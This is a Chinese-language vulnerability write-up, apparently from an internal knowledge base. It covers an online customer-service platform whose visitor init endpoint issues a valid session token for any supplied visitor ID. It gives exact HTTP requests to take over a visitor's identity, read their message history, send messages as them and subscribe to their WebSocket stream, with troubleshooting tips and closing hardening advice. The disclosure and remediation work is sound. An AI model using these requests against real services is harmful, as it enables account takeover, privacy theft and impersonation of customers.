# OCS 在线客服中台 `/api/v1/v/init` 任意 vid 直接铸造 token → 匿名接管任意访客身份

## 0. 一句话

访客端初始化接口 `POST /api/v1/v/init` 的 `body.vid` 由客户端完全控制，服务端不校验该 vid 是否属于请求方，直接为它签发合法 `tk`。只要拿到任一访客 vid，就能在不登录、无 Cookie、无验证码的情况下取得该访客的会话 token，读取全部历史消息、以其名义发消息、订阅其实时会话。

## 1. 前置条件

- 目标访客端 API 可达，通常为 `https://<host>:1793/api/v1/v/*`（本家族 1791/1792 多为 WS 宿主，1793 为 HTTP API）。
- 公开租户 key（`cid`）：出现在客服前端页 URL `?key=<cid>` / `/#/?key=<cid>` 或前端 JS 里。属公开资源，但按凭据对待，不要写进报告正文。
- 目标访客 `vid`：雪花 ID 数字串。来源：客服分享的会话链接 `?vid=`、Referer、日志/埋点、同站其它 IDOR 接口回显。
- 不需要：账号、Cookie、图形验证码、短信、CSRF token、目标访客在线。

## 2. 复现（3 发请求）

### 2.1 基线：拿自己的访客身份（确认 key 有效）

```http
POST /api/v1/v/init HTTP/1.1
Host: <host>:1793
Content-Type: application/json

{"cid":"<PUBLIC_KEY>","vid":"","lang":"zh-cn","pf":"desktop","gid":"","sa":""}
```

成功回包：

```json
{"code":200,"data":{"vid":"<SELF_VID>","tk":"<SELF_TK>","cp":{"id":"<CP_ID>"},"as":1}}
```

> `cp.id` 是租户数字 ID；**除 init 外的所有接口**，body/query 里的 `cid` 都要填 `cp.id`，填公开 key 会 `code=500`。

### 2.2 接管：只把 body.vid 换成受害者 vid

```http
POST /api/v1/v/init HTTP/1.1
Host: <host>:1793
Content-Type: application/json

{"cid":"<PUBLIC_KEY>","vid":"<VICTIM_VID>","lang":"zh-cn","pf":"desktop","gid":"","sa":""}
```

回包（`data.vid` 就是受害者 vid，`data.tk` 是刚签发的合法 token）：

```json
{"code":200,"data":{"vid":"<VICTIM_VID>","tk":"<VICTIM_TK>","cp":{"id":"<CP_ID>"},"as":1}}
```

同一 vid 再发一次会返回**另一个**不同的 tk，`data.vid` 仍是被指定的 vid → 服务端按请求体 vid 现签 token，不存在归属绑定。

### 2.3 验证 token 真实可用

```http
POST /api/v1/v/message/get?cid=<CP_ID> HTTP/1.1
Host: <host>:1793
Content-Type: application/json
x-v-token: <VICTIM_TK>

{"cid":"<CP_ID>","vid":"<VICTIM_VID>"}
```

→ 200 + 业务 JSON（历史消息）。同一路径不带 `x-v-token` 时返回 `{"code":401,"msg":"未登录或token已过期"}`。

可选延伸：

- `POST /api/v1/v/bc?cid=<CP_ID>` + `{"cid":"<CP_ID>","vid":"<VICTIM_VID>"}` → 返回会话 conId 与分配坐席；对从未建会话的 vid 会新建会话并派单，**慎用、勿批量**。
- `POST /api/v1/v/message/send?cid=<CP_ID>` → 以受害者身份发消息（写侧细节见同族条目 KB 723）。
- STOMP：`wss://<host>:1793/api/v1/v/ws/000/<8位随机>/websocket`，CONNECT 帧头带 `x-v-token:<VICTIM_TK>`、`vid:<VICTIM_VID>`、`cid:<CP_ID>`，回 `CONNECTED ... user-name:<CP_ID>_<VICTIM_VID>`（帧头伪造细节见 KB 729）。

## 3. 判据

- **阳性（核心）**：`/init` 请求 `body.vid=<他人 vid>`，响应 `code=200` 且 `data.vid` 回显该 vid、`data.tk` 非空 → 服务端为任意指定 vid 签发 token。
- **强化**：同一 vid 连续两次 init 得到两个不同 tk，但 `data.vid` 相同 → 排除缓存/回显，确认是现签。
- **可用性**：用该 tk 调 `/message/get` 或 `/bc` 能进入业务层；不带 token 同路径返回 401 → tk 被全局鉴权拦截器认可。
- **身份确认**：WS CONNECT 的 `user-name` 形如 `<CP_ID>_<VICTIM_VID>`，或 `/message/get` 返回的 `data.mes[].vid` 均为受害者 vid。

## 4. 失败常见原因

1. `init` 的 `body.cid` 填了 `cp.id` → 500/参数错误；**init 只认公开 key**。
2. 非 init 接口仍填公开 key → 统一 `{"code":500,"msg":"操作失败"}`。
3. 鉴权头写成 query/Cookie → 401；必须是 header `x-v-token`。
4. 缺 `Content-Type: application/json` → 请求体解析为空。
5. 本机走系统代理 → `CONNECT ... 502` / SSL 错误；curl 加 `--noproxy "*" -k`，Python 里 `proxies={"http":None,"https":None}`。
6. `vid` 格式不对（非数字雪花串）→ 参数校验失败；`vid` 留空是"新建访客"，不是接管。
7. 目标前置网关只放通 `/api/v1/v/*`，`/api/v1/u/*`（坐席端）不可达属正常，不代表漏洞不存在。

## 5. 影响

- 读该 vid 的历史会话全文（称呼、订单、联系方式等上下文）。
- 冒名发消息 → 坐席端按 conId 拉取时与访客本人发言无法区分 → 钓鱼/伪造指令/社工。
- 订阅该访客实时消息（配合 WS 帧头伪造）。
- 一次 init 即得身份，无需先拿自己的 token 再做 vid 替换。

## 6. 与同族条目的关系（同一根因的不同原语）

- 本条 = **身份获取原语**：init 直接为指定 vid 铸 token。
- KB 723 `message/send` 写侧越权：已有自己的 tk，把 body.vid 换成他人。
- KB 190 `conversation/history` / `message/get` 读侧 IDOR：已有自己的 tk，把 body.vid 换成他人。
- KB 729 STOMP principal 伪造：任意 tk + CONNECT 帧头 vid 订阅。

共同根因：访客身份只由请求参数里的 vid 决定，token 与 vid 不做绑定校验。

## 7. 加固建议

- `init` 拒绝客户端指定非空 `vid`，或在签发前校验 vid 与既有凭据/签名绑定。
- token 中固化 vid，所有接口只信 token 里的 vid，忽略 body.vid。
- 对 init 加设备指纹/风控与本租户 vid 归属校验。